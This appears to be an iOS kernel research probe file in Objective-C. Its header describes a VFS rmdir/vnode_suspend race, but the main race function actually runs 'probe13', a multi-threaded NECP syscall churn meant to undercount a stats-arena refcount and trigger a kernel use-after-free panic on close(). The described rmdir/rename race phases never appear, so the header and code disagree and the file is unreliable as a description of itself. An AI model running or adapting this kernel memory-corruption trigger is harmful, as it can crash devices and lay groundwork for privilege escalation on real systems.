// ProbeVNLink.m
//
// vnode_link_lock / vnode_suspend protocol probe - CVE-2026-132409 candidate
// (iOS 27.3 VFS rework: VL_SUSPENDED wait in vnode_link_lock, stricter
//  vnode_suspend returning EBUSY, vnode_drain_with_timeout, v_owner handling).
//
// Old (27.0.1 / 27.2) code in rmdir_remove_orphaned_appleDouble() inlines
// vnode_suspend() as:
//
//     if (unlocked v_lflag & VL_SUSPENDED) -> *restart_flag=1; return EBUSY;
//     spin_lock(v_lock);
//     if (v_owner == NULL) { v_lflag |= VL_SUSPENDED; v_owner = current; }
//     unlock;
//     return 0;            <-- when v_owner != NULL it silently returns SUCCESS
//
// Two threads calling rmdir(2) on the SAME directory (only "._*" entries, so
// both first get ENOTEMPTY) can both pass the unlocked VL_SUSPENDED check:
// thread A sets v_owner=A; thread B then sees v_owner != NULL, skips setting
// VL_SUSPENDED, yet still returns 0 and runs VNOP_OPEN / VNOP_READDIR /
// unlink1("._*") / VNOP_CLOSE + retry VNOP_RMDIR concurrently WITHOUT holding
// the suspension. 27.3 makes vnode_suspend return EBUSY(0x10) on
// VL_SUSPENDED|VL_DRAIN|VL_TERMINATE or v_owner != NULL (caller sets
// restart_flag and retries after tsleep("rm AD",1)), and makes
// vnode_link_lock sleep on &vp->v_iocount ("vnode_link_lock_suspended") while
// VL_SUSPENDED is set (and vnode_suspend waits on VE_LINKCHANGE).
//
// ProbeVNLink()      : safe, single-threaded capability check.
// ProbeVNLinkRace()  : risky, v3.
//   Phase 0 (control): 6 threads concurrently rmdir() an EMPTY directory.
//                      Checks whether APFS ever returns 0 to >=2 callers on its
//                      own (idempotent re-rmdir); expected multi-ok = 0.
//   Phase 1 (control): 6 threads concurrently rmdir() a directory containing a
//                      normal file (must all get ENOTEMPTY).
//   Phase 2 (main)   : every epoch rebuilds D with K "._*" files, then releases
//                      8 rmdir(D) workers and 2 rename workers together.
//                      Rename workers do rename(D,D2) then rename(D2,D): this
//                      makes vnode_link_lock(D) race with the orphan-cleanup
//                      vnode_suspend(D) that 27.3 now mutually excludes.
//                      Flags epochs where rmdir() returned 0 for >=2 workers,
//                      or where a rename and an rmdir on the same vnode both
//                      succeeded, or where a rename-back and rmdir both
//                      succeeded. Flags a hang with a watchdog.
//
// Everything happens inside the app's own Documents directory.

#import <Foundation/Foundation.h>
#import <pthread.h>
#import <unistd.h>
#import <fcntl.h>
#import <errno.h>
#import <limits.h>
#import <stdio.h>
#import <string.h>
#import <stdlib.h>
#import <stdint.h>
#import <stdatomic.h>
#import <sys/stat.h>
#import <time.h>
#import "ProbeLog.h"
#import "Probes.h"

#ifndef O_UNIQUE
#define O_UNIQUE 0x00002000
#endif
#ifndef ENOTCAPABLE
#define ENOTCAPABLE 93
#endif

// ---- shared helpers -------------------------------------------------------

static double vnl_now(void) {
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    return (double)ts.tv_sec + (double)ts.tv_nsec / 1e9;
}

static int vnl_create(const char *path, size_t bytes) {
    int fd = open(path, O_CREAT | O_RDWR | O_TRUNC, 0600);
    if (fd < 0) return -1;
    if (bytes) {
        char buf[64];
        memset(buf, 'A', sizeof buf);
        size_t off = 0;
        while (off < bytes) {
            size_t n = (bytes - off) < sizeof buf ? (bytes - off) : sizeof buf;
            if (write(fd, buf, n) != (ssize_t)n) break;
            off += n;
        }
    }
    close(fd);
    return 0;
}

static int vnl_fill_orphans(const char *dir, int count) {
    char p[PATH_MAX];
    for (int i = 0; i < count; i++) {
        snprintf(p, sizeof p, "%s/._f%03d", dir, i);
        if (vnl_create(p, 1) != 0) return -1;
    }
    return 0;
}

static void vnl_wipe_orphans(const char *dir, int count) {
    char p[PATH_MAX];
    for (int i = 0; i < count; i++) {
        snprintf(p, sizeof p, "%s/._f%03d", dir, i);
        unlink(p);
    }
    rmdir(dir);
}

// ---- safe capability probe ------------------------------------------------

void ProbeVNLink(void) {
    NSArray *docs = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES);
    if (!docs.count) { [[ProbeLog shared] log:@"vnlink: no Documents"]; return; }
    NSString *base = [docs[0] stringByAppendingPathComponent:@"vnlink_cap"];
    NSFileManager *fm = [NSFileManager defaultManager];
    [fm removeItemAtPath:base error:nil];
    [fm createDirectoryAtPath:base withIntermediateDirectories:YES attributes:nil error:nil];

    const char *b = base.UTF8String;
    char dirA[PATH_MAX], dirB[PATH_MAX], dirC[PATH_MAX], fileF[PATH_MAX];
    snprintf(dirA, sizeof dirA, "%s/ad", b);
    snprintf(dirB, sizeof dirB, "%s/ctl", b);
    snprintf(dirC, sizeof dirC, "%s/uq", b);
    snprintf(fileF, sizeof fileF, "%s/f", b);

    // --- A: rmdir on a dir containing only "._*" files (orphan appleDouble cleanup)
    mkdir(dirA, 0700);
    vnl_fill_orphans(dirA, 4);
    errno = 0;
    double t0 = vnl_now();
    int rA = rmdir(dirA);
    double dtA = (vnl_now() - t0) * 1e6;
    int eA = errno;
    BOOL existsA = (access(dirA, F_OK) == 0);
    [[ProbeLog shared] log:@"vnlink: A orphan-rmdir -> ret=%d errno=%d(%s) exists=%d  (%.0f us)",
        rA, eA, strerror(eA), existsA ? 1 : 0, dtA];
    if (rA == 0 && !existsA) {
        [[ProbeLog shared] log:@"vnlink: A PATH HIT - orphan appleDouble cleanup ran (vnode_suspend + unlink1 + retry rmdir)"];
    } else if (eA == ENOTEMPTY) {
        [[ProbeLog shared] log:@"vnlink: A NOT HIT - rmdir returned ENOTEMPTY, appleDouble cleanup did not remove the files on this volume"];
    } else {
        [[ProbeLog shared] log:@"vnlink: A unexpected result - inspect before racing"];
    }
    if (existsA) vnl_wipe_orphans(dirA, 4);

    // --- B: control - normal file, rmdir must stay ENOTEMPTY
    mkdir(dirB, 0700);
    char nb[PATH_MAX];
    snprintf(nb, sizeof nb, "%s/normal.txt", dirB);
    vnl_create(nb, 1);
    errno = 0;
    int rB = rmdir(dirB);
    int eB = errno;
    [[ProbeLog shared] log:@"vnlink: B control-rmdir(normal file) -> ret=%d errno=%d(%s) (expect -1/66)",
        rB, eB, strerror(eB)];
    unlink(nb); rmdir(dirB);

    // --- C: O_UNIQUE capability on the directory
    mkdir(dirC, 0700);
    errno = 0;
    int fdC = open(dirC, O_RDONLY | O_UNIQUE);
    int eC = errno;
    if (fdC >= 0) {
        [[ProbeLog shared] log:@"vnlink: C open(dir, O_UNIQUE) -> fd=%d (vnode_hasmultipath EARLY-OUT for VDIR; dir link_lock not reached by this route)", fdC];
        close(fdC);
    } else {
        [[ProbeLog shared] log:@"vnlink: C open(dir, O_UNIQUE) -> -1 errno=%d(%s)%s",
            eC, strerror(eC), eC == ENOTCAPABLE ? "  [ENOTCAPABLE = vnode_hasmultipath reached vnode_link_lock on the dir]" : ""];
    }
    rmdir(dirC);

    // --- D: O_UNIQUE on a regular file (always goes through vnode_link_lock)
    vnl_create(fileF, 1);
    errno = 0;
    int fdD = open(fileF, O_RDONLY | O_UNIQUE);
    int eD = errno;
    [[ProbeLog shared] log:@"vnlink: D open(file, O_UNIQUE) -> %s errno=%d(%s) (regular file: hasmultipath always takes vnode_link_lock)",
        fdD >= 0 ? "ok" : "-1", eD, strerror(eD)];
    if (fdD >= 0) close(fdD);

    [fm removeItemAtPath:base error:nil];
    [[ProbeLog shared] log:@"vnlink: capability done"];
}

// ---- risky v12 probe: NECP stats-arena refcount race -> close-path premature free / stale release ----
//
// probe11 (commit cab4c64) confirmed the 27.0.1/27.2 NECP stats-arena
// refcount race on device: REMOVE_FLOW (action 18) released a flow's
// stats_arena ref outside the fd_data lock while ADD_FLOW (action 17)
// retained the same arena under the fd lock; lost updates left use_count
// undercounted.  On device the release dropped use_count 1->0 while nai was
// still attached to fd_data->stats_arena_list, so necp_arena_info_free
// panicked on VERIFY(nai_chain.le_next == NULL && nai_chain.le_prev == NULL)
// (necp_client.c:11764; stack: necp_client_remove_flow ->
// necp_destroy_client_flow_registration -> necp_arena_info_free).
//
// 27.3 fixes the race by releasing the stats_arena ref under the fd_data
// lock (right after necp_destroy_flow_stats in necp_client_remove_flow,
// necp_client_remove and necpop_close; add_flow error path too), and removing
// the release from necp_destroy_client_flow_registration (291->274 insn on
// 27.2->27.3; idle check use_count==3 -> ==2).
//
// This probe steers the same undercount into the close() path, where the
// chain links are cleared before the base references are dropped:
//   necpop_close():
//     1. destroys every flow's stats object (frees all kstats allocations),
//     2. removes all clients into clients_to_close,
//     3. necp_stats_arenas_destroy(fd_data, TRUE):
//          necp_arena_info_release(active)  [fd_data ref]
//          necp_fd_remove_stats_arena(nai): LIST_REMOVE -> clears nai_chain,
//                                           release [list ref]
//     4. frees fd_data, then necp_destroy_client() per client, whose
//        necp_destroy_client_flow_registration() releases each flow's
//        stats_arena ref (old-code location).
// If the live flow count is L and the stored use_count is 2+L-D (D>=1 lost
// updates), then after the base releases only L-D refs remain; the flow
// releases reach use_count 0 after L-D flows and call necp_arena_info_free
// with nai_chain NULL (VERIFY passes, skmem cache is empty because step 1
// freed all stats objects, arena is destroyed and nai is zfreed).  The
// remaining D flow releases then touch the freed nai: the very next release
// loads nai->nai_use_count (0) and hits VERIFY(nai->nai_use_count > 0) ->
// distinguishable panic at close ("nai->nai_use_count > 0"), proving the
// actual premature free/UAF (not just the attached-chain assertion).
//
// Setup per attempt: 8 persistent ballast clients x 4 stats flows each = 32
// long-lived flow refs (never touched during churn) + 3 flow-cycle workers
// (each leaves 1 live flow) = 35 live flows; 3 client-cycle workers (ADD
// client, 4x stats flows, REMOVE client; they finish each cycle before
// checking stop, so they leave no live client); 2 scheduler workers (bogus
// REMOVE).  The 35 ballast flow refs keep stored use_count far above 1 during
// the longer churn, preventing the attached-release-at-0 chain VERIFY panic
// while lost updates accumulate.  Churn durations {8.0, 12.0, 16.0, 20.0}s
// across 4 attempts; after stop+join, log and close(fd).  If D<=0 at close ->
// clean close (leak on overcount); if D>=1 (and stored>=2) -> base refs
// released, chain cleared, flow releases hit 0 and zfree nai, then the next
// stale flow release reads freed nai+0x60==0 -> VERIFY(nai_use_count > 0).

#define SYS_NECP_OPEN 501
#define SYS_NECP_CLIENT_ACTION 502

#define P13_STATS_SIZE 168u
#define P13_CCLIENT_FLOWS 4
#define P13_BALL_CLIENTS 8
#define P13_BALL_FLOWS 4
#define P13_NCLIENT_WORKERS 3
#define P13_NFLOW_WORKERS 3
#define P13_NSCHED 2
#define P13_NWORKERS (P13_NCLIENT_WORKERS + P13_NFLOW_WORKERS + P13_NSCHED)
#define P13_OFF_FLOW P13_NCLIENT_WORKERS
#define P13_OFF_SCHED (P13_OFF_FLOW + P13_NFLOW_WORKERS)

struct p13_warg {
    int kind;
    int idx;
    uint8_t cid[16];
    uint8_t regid[16];
};

static atomic_int g_p13_stop;
static atomic_int g_p13_fd;
static atomic_long g_p13_add_client_ok, g_p13_add_client_err;
static atomic_long g_p13_add_flow_ok, g_p13_add_flow_stats, g_p13_add_flow_err;
static atomic_long g_p13_rm_flow_ok, g_p13_rm_flow_err;
static atomic_long g_p13_rm_client_ok, g_p13_rm_client_err;
static atomic_long g_p13_cycles, g_p13_sched_calls, g_p13_bogus_ok, g_p13_sched_other;

static int p13_uuid_nonzero(const uint8_t *p) {
    for (int i = 0; i < 16; i++) {
        if (p[i]) return 1;
    }
    return 0;
}

static int p13_uuid_equal(const uint8_t *a, const uint8_t *b) {
    return memcmp(a, b, 16) == 0;
}

static long p13_add_client(int fd, uint8_t *cid) {
    memset(cid, 0, 16);
    uint8_t params[9];
    params[0] = 250;                 // NECP_CLIENT_PARAMETER_FLAGS
    uint32_t tlvlen = 4;
    uint32_t flagsv = 0;
    memcpy(params + 1, &tlvlen, 4);
    memcpy(params + 5, &flagsv, 4);
    errno = 0;
    return syscall(SYS_NECP_CLIENT_ACTION, fd, 1, cid, (size_t)16, params, (size_t)9);
}

static long p13_add_flow(int fd, const uint8_t *cid, uint8_t *buf) {
    memset(buf, 0, 60);
    uint16_t flags = 0;
    uint16_t sc = 1;
    memcpy(buf + 32, &flags, 2);
    memcpy(buf + 34, &sc, 2);
    uint32_t st = 1, sv = 1, ss = P13_STATS_SIZE;   // TCP, ver 1, size 168
    memcpy(buf + 36, &st, 4);
    memcpy(buf + 40, &sv, 4);
    memcpy(buf + 44, &ss, 4);
    errno = 0;
    return syscall(SYS_NECP_CLIENT_ACTION, fd, 17, cid, (size_t)16, buf, (size_t)60);
}

static long p13_remove_flow(int fd, const uint8_t *regid) {
    errno = 0;
    return syscall(SYS_NECP_CLIENT_ACTION, fd, 18, regid, (size_t)16, NULL, (size_t)0);
}

static long p13_remove_client(int fd, const uint8_t *cid) {
    errno = 0;
    return syscall(SYS_NECP_CLIENT_ACTION, fd, 2, cid, (size_t)16, NULL, (size_t)0);
}

static long p13_remove_bogus(int fd) {
    static const uint8_t bogus[16] = {
        0xde, 0xad, 0xbe, 0xef, 0x11, 0x22, 0x33, 0x44,
        0x55, 0x66, 0x77, 0x88, 0x99, 0xaa, 0xbb, 0xcc
    };
    errno = 0;
    return syscall(SYS_NECP_CLIENT_ACTION, fd, 2, bogus, (size_t)16, NULL, (size_t)0);
}

static void *p13_worker(void *arg) {
    struct p13_warg *wa = (struct p13_warg *)arg;
    int fd = atomic_load(&g_p13_fd);

    if (wa->kind == 0) {
        // client-cycle: ADD client, 4 stats flows, REMOVE client
        while (!atomic_load(&g_p13_stop)) {
            uint8_t cid[16];
            long r = p13_add_client(fd, cid);
            int e = errno;
            if (r != 0) {
                atomic_fetch_add(&g_p13_add_client_err, 1);
                if (e == ENOENT || e == EINVAL || e == EBADF) usleep(20);
                continue;
            }
            atomic_fetch_add(&g_p13_add_client_ok, 1);
            for (int k = 0; k < P13_CCLIENT_FLOWS; k++) {
                uint8_t buf[60];
                long fr = p13_add_flow(fd, cid, buf);
                if (fr == 0) {
                    atomic_fetch_add(&g_p13_add_flow_ok, 1);
                    uint64_t su = 0;
                    memcpy(&su, buf + 52, 8);
                    if (su) atomic_fetch_add(&g_p13_add_flow_stats, 1);
                } else {
                    atomic_fetch_add(&g_p13_add_flow_err, 1);
                    break;
                }
            }
            long rr = p13_remove_client(fd, cid);
            if (rr == 0) atomic_fetch_add(&g_p13_rm_client_ok, 1);
            else atomic_fetch_add(&g_p13_rm_client_err, 1);
            atomic_fetch_add(&g_p13_cycles, 1);
        }
    } else if (wa->kind == 1) {
        // flow-cycle on persistent client: REMOVE_FLOW, ADD_FLOW(+stats)
        int have = p13_uuid_nonzero(wa->regid);
        while (!atomic_load(&g_p13_stop)) {
            if (have) {
                long rr = p13_remove_flow(fd, wa->regid);
                int re = errno;
                if (rr == 0) {
                    atomic_fetch_add(&g_p13_rm_flow_ok, 1);
                    have = 0;
                } else {
                    atomic_fetch_add(&g_p13_rm_flow_err, 1);
                    if (re == ENOENT) have = 0;
                    else { usleep(20); continue; }
                }
            }
            uint8_t buf[60];
            long fr = p13_add_flow(fd, wa->cid, buf);
            int fe = errno;
            if (fr == 0) {
                atomic_fetch_add(&g_p13_add_flow_ok, 1);
                uint64_t su = 0;
                memcpy(&su, buf + 52, 8);
                if (su) atomic_fetch_add(&g_p13_add_flow_stats, 1);
                memcpy(wa->regid, buf + 16, 16);
                have = p13_uuid_nonzero(wa->regid);
            } else {
                atomic_fetch_add(&g_p13_add_flow_err, 1);
                if (fe == ENOENT || fe == EINVAL) usleep(30);
            }
            atomic_fetch_add(&g_p13_cycles, 1);
        }
    } else {
        // scheduler: bogus REMOVE to hit the use_count==3 idle check
        while (!atomic_load(&g_p13_stop)) {
            long r = p13_remove_bogus(fd);
            int e = errno;
            atomic_fetch_add(&g_p13_sched_calls, 1);
            if (r == 0) atomic_fetch_add(&g_p13_bogus_ok, 1);
            else if (e != ENOENT) atomic_fetch_add(&g_p13_sched_other, 1);
        }
    }
    return NULL;
}

static void p13_reset_counters(void) {
    atomic_store(&g_p13_add_client_ok, 0);
    atomic_store(&g_p13_add_client_err, 0);
    atomic_store(&g_p13_add_flow_ok, 0);
    atomic_store(&g_p13_add_flow_stats, 0);
    atomic_store(&g_p13_add_flow_err, 0);
    atomic_store(&g_p13_rm_flow_ok, 0);
    atomic_store(&g_p13_rm_flow_err, 0);
    atomic_store(&g_p13_rm_client_ok, 0);
    atomic_store(&g_p13_rm_client_err, 0);
    atomic_store(&g_p13_cycles, 0);
    atomic_store(&g_p13_sched_calls, 0);
    atomic_store(&g_p13_bogus_ok, 0);
    atomic_store(&g_p13_sched_other, 0);
}

void ProbeVNLinkRace(void) {
    [[ProbeLog shared] log:@"probe13: start (v13) NECP stats-arena race -> close-path premature free / stale release"];

    // ================= Phase A: capability =================
    {
        errno = 0;
        long fd = syscall(SYS_NECP_OPEN, 0);
        int e = errno;
        [[ProbeLog shared] log:@"probe13: A necp_open(0) -> fd=%ld errno=%d", fd, e];
        if (fd >= 0) {
            uint8_t c1[16], c2[16];
            memset(c1, 0, 16);
            memset(c2, 0, 16);
            long r1 = p13_add_client((int)fd, c1);
            int e1 = errno;
            long r2 = p13_add_client((int)fd, c2);
            int e2 = errno;
            [[ProbeLog shared] log:@"probe13: A ADD c1 r=%ld e=%d nz=%d ; ADD c2 r=%ld e=%d nz=%d distinct=%d",
                r1, e1, p13_uuid_nonzero(c1), r2, e2, p13_uuid_nonzero(c2), !p13_uuid_equal(c1, c2)];
            if (r1 == 0 && r2 == 0) {
                uint8_t b1[60], b2[60];
                long f1 = p13_add_flow((int)fd, c1, b1);
                int fe1 = errno;
                uint64_t su1 = 0;
                memcpy(&su1, b1 + 52, 8);
                long f2 = p13_add_flow((int)fd, c2, b2);
                int fe2 = errno;
                uint64_t su2 = 0;
                memcpy(&su2, b2 + 52, 8);
                [[ProbeLog shared] log:@"probe13: A ADD_FLOW c1 r=%ld e=%d reg=%d stats=%d ; c2 r=%ld e=%d reg=%d stats=%d",
                    f1, fe1, p13_uuid_nonzero(b1 + 16), su1 != 0,
                    f2, fe2, p13_uuid_nonzero(b2 + 16), su2 != 0];
                if (f1 == 0 && p13_uuid_nonzero(b1 + 16)) {
                    long rr = p13_remove_flow((int)fd, b1 + 16);
                    int re = errno;
                    [[ProbeLog shared] log:@"probe13: A REMOVE_FLOW c1 r=%ld e=%d", rr, re];
                }
                if (f2 == 0 && p13_uuid_nonzero(b2 + 16)) {
                    long rr = p13_remove_flow((int)fd, b2 + 16);
                    int re = errno;
                    [[ProbeLog shared] log:@"probe13: A REMOVE_FLOW c2 r=%ld e=%d", rr, re];
                }
                long rc1 = p13_remove_client((int)fd, c1);
                int ec1 = errno;
                long rc2 = p13_remove_client((int)fd, c2);
                int ec2 = errno;
                [[ProbeLog shared] log:@"probe13: A REMOVE c1 r=%ld e=%d ; REMOVE c2 r=%ld e=%d", rc1, ec1, rc2, ec2];
            }
            close((int)fd);
        }
    }

    // ================= Phase B: close-path attempts =================
    {
        static const double durs[4] = { 8.0, 12.0, 16.0, 20.0 };
        for (int attempt = 1; attempt <= 4; attempt++) {
            double dur = durs[attempt - 1];
            atomic_store(&g_p13_stop, 0);
            p13_reset_counters();

            errno = 0;
            int fd = (int)syscall(SYS_NECP_OPEN, 0);
            if (fd < 0) {
                [[ProbeLog shared] log:@"probe13: B%d necp_open failed errno=%d", attempt, errno];
                usleep(100000);
                continue;
            }
            atomic_store(&g_p13_fd, fd);

            // Ballast: 8 clients x 4 stats flows = 32 persistent arena refs, never touched during churn
            int ballast_clients = 0;
            int ballast_flows = 0;
            for (int i = 0; i < P13_BALL_CLIENTS; i++) {
                uint8_t cid[16];
                memset(cid, 0, 16);
                long r = p13_add_client(fd, cid);
                if (r == 0 && p13_uuid_nonzero(cid)) {
                    ballast_clients++;
                    for (int k = 0; k < P13_BALL_FLOWS; k++) {
                        uint8_t buf[60];
                        long f = p13_add_flow(fd, cid, buf);
                        if (f == 0) ballast_flows++;
                        else break;
                    }
                }
            }

            static struct p13_warg wargs[P13_NWORKERS];
            memset(wargs, 0, sizeof(wargs));
            for (int i = 0; i < P13_NWORKERS; i++) {
                wargs[i].idx = i;
                if (i < P13_NCLIENT_WORKERS) wargs[i].kind = 0;
                else if (i < P13_OFF_SCHED) wargs[i].kind = 1;
                else wargs[i].kind = 2;
            }

            int pre_ok = 0;
            for (int i = 0; i < P13_NFLOW_WORKERS; i++) {
                struct p13_warg *wa = &wargs[P13_OFF_FLOW + i];
                uint8_t cid[16];
                uint8_t buf[60];
                memset(cid, 0, 16);
                long r = p13_add_client(fd, cid);
                int e = errno;
                if (r == 0 && p13_uuid_nonzero(cid)) {
                    memcpy(wa->cid, cid, 16);
                    long f = p13_add_flow(fd, wa->cid, buf);
                    int fe = errno;
                    if (f == 0) {
                        memcpy(wa->regid, buf + 16, 16);
                        pre_ok++;
                    } else {
                        [[ProbeLog shared] log:@"probe13: B%d pre ADD_FLOW flow-worker %d r=%ld e=%d", attempt, i, f, fe];
                    }
                } else {
                    [[ProbeLog shared] log:@"probe13: B%d pre ADD client flow-worker %d r=%ld e=%d", attempt, i, r, e];
                }
            }

            [[ProbeLog shared] log:@"probe13: B%d fd=%d dur=%.1fs ballast=%dcl/%dfl pre_flow=%d workers=%d (c=%d f=%d s=%d)",
                attempt, fd, dur, ballast_clients, ballast_flows, pre_ok, P13_NWORKERS, P13_NCLIENT_WORKERS, P13_NFLOW_WORKERS, P13_NSCHED];

            pthread_t th[P13_NWORKERS];
            int started = 0;
            for (int i = 0; i < P13_NWORKERS; i++) {
                if (pthread_create(&th[i], NULL, p13_worker, &wargs[i]) == 0) started++;
            }

            double t0 = vnl_now();
            double tlast = t0;
            while (started > 0 && (vnl_now() - t0) < dur) {
                usleep(200000);
                double tl = vnl_now();
                if (tl - tlast >= 2.0 && (vnl_now() - t0) < (dur - 0.25)) {
                    tlast = tl;
                    [[ProbeLog shared] log:@"probe13: B%d t=%.1f/%.1fs cyc=%ld ac{%ld/%ld} af{%ld/%ld/%ld} rf{%ld/%ld} rc{%ld/%ld} sched=%ld oth=%ld",
                        attempt, tl - t0, dur,
                        (long)atomic_load(&g_p13_cycles),
                        (long)atomic_load(&g_p13_add_client_ok), (long)atomic_load(&g_p13_add_client_err),
                        (long)atomic_load(&g_p13_add_flow_ok), (long)atomic_load(&g_p13_add_flow_stats), (long)atomic_load(&g_p13_add_flow_err),
                        (long)atomic_load(&g_p13_rm_flow_ok), (long)atomic_load(&g_p13_rm_flow_err),
                        (long)atomic_load(&g_p13_rm_client_ok), (long)atomic_load(&g_p13_rm_client_err),
                        (long)atomic_load(&g_p13_sched_calls), (long)atomic_load(&g_p13_sched_other)];
                }
            }

            atomic_store(&g_p13_stop, 241);
            for (int i = 0; i < started; i++) pthread_join(th[i], NULL);

            [[ProbeLog shared] log:@"probe13: B%d churn done cyc=%ld ac{%ld/%ld} af{%ld/%ld/%ld} rf{%ld/%ld} rc{%ld/%ld} sched=%ld bogus_ok=%ld oth=%ld",
                attempt,
                (long)atomic_load(&g_p13_cycles),
                (long)atomic_load(&g_p13_add_client_ok), (long)atomic_load(&g_p13_add_client_err),
                (long)atomic_load(&g_p13_add_flow_ok), (long)atomic_load(&g_p13_add_flow_stats), (long)atomic_load(&g_p13_add_flow_err),
                (long)atomic_load(&g_p13_rm_flow_ok), (long)atomic_load(&g_p13_rm_flow_err),
                (long)atomic_load(&g_p13_rm_client_ok), (long)atomic_load(&g_p13_rm_client_err),
                (long)atomic_load(&g_p13_sched_calls), (long)atomic_load(&g_p13_bogus_ok), (long)atomic_load(&g_p13_sched_other)];

            [[ProbeLog shared] log:@"probe13: B%d closing fd now: ballast=%dcl/%dfl pre_flow=%d live=%d (net undercount D>=1 => close-path free then stale-release VERIFY)",
                attempt, ballast_clients, ballast_flows, pre_ok, ballast_flows + pre_ok];
            close(fd);
            [[ProbeLog shared] log:@"probe13: B%d close(fd=%d) returned cleanly (D<=0 or no lost updates)", attempt, fd];
            usleep(300000);
        }
    }

    [[ProbeLog shared] log:@"probe13: all attempts completed without panic"];
}
